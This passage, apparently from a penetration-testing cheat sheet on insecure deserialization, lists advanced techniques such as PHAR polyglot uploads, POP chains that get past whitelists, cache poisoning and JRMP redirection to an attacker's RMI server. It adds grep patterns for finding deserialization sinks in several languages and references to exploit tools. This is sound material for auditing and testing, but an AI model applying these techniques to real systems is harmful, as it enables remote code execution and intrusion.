2. PHAR + XXE pivot: XXE reads a PHAR file via phar:// wrapper
   to trigger PHP deserialization

3. Custom whitelist bypass: Only 2-3 classes allowed →
   build POP chain from those classes alone

4. Signed payloads: Need to recover HMAC key via timing attack
   or source leak before crafting payload

5. Polyglot files: Upload a valid image that is also a valid PHAR archive
   → trigger via getimagesize() or similar

6. Deserialization via cache: Poison a Memcached/Redis entry
   with a serialized payload; app deserializes on next read

7. Gadget chain via template engine: Deserialize object that
   triggers Twig/Blade/Smarty template rendering with controlled input
   
8. Java filter bypass via JRMP: Use JRMPClient gadget to redirect
   deserialization to attacker-controlled Java RMI server,
   bypassing class whitelist on the original endpoint
```

### Source Code Audit Keywords

```bash
# PHP
grep -rn "unserialize\|Serializable\|__wakeup\|__destruct\|phar://" . --include="*.php"

# Python
grep -rn "pickle.loads\|pickle.load\|yaml.load\|jsonpickle.decode\|marshal.loads" . --include="*.py"

# Java
grep -rn "ObjectInputStream\|readObject\|XStream\|ObjectMapper\|enableDefaultTyping" . -r --include="*.java"

# Node.js
grep -rn "unserialize\|node-serialize\|funcster" . --include="*.js"

# Ruby
grep -rn "Marshal.load\|YAML.load\|Psych.load" . --include="*.rb"

# .NET
grep -rn "BinaryFormatter\|NetDataContractSerializer\|JavaScriptSerializer\|TypeNameHandling" . -r
```

---

## References

- [PayloadsAllTheThings - Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
- [HackTricks - Deserialization](https://book.hacktricks.xyz/pentesting-web/deserialization)
- [PortSwigger - Insecure Deserialization](https://portswigger.net/web-security/deserialization)
- [ysoserial](https://github.com/frohoff/ysoserial)
- [ysoserial.net](https://github.com/pwntester/ysoserial.net)
- [PHPGGC](https://github.com/ambionics/phpggc)
- [elttam - Ruby Deserialization](https://www.elttam.com/blog/ruby-deserialization/)
- [Friday the 13th JSON Attacks (BlackHat)](https://www.blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-JSON-Attacks-wp.pdf)
- [Exploiting ViewState - Soroush Dalili](https://soroush.me/blog/)
- [badsecrets](https://github.com/blacklanternsecurity/badsecrets)
- [blackserial](https://github.com/darkpills/blackserial)
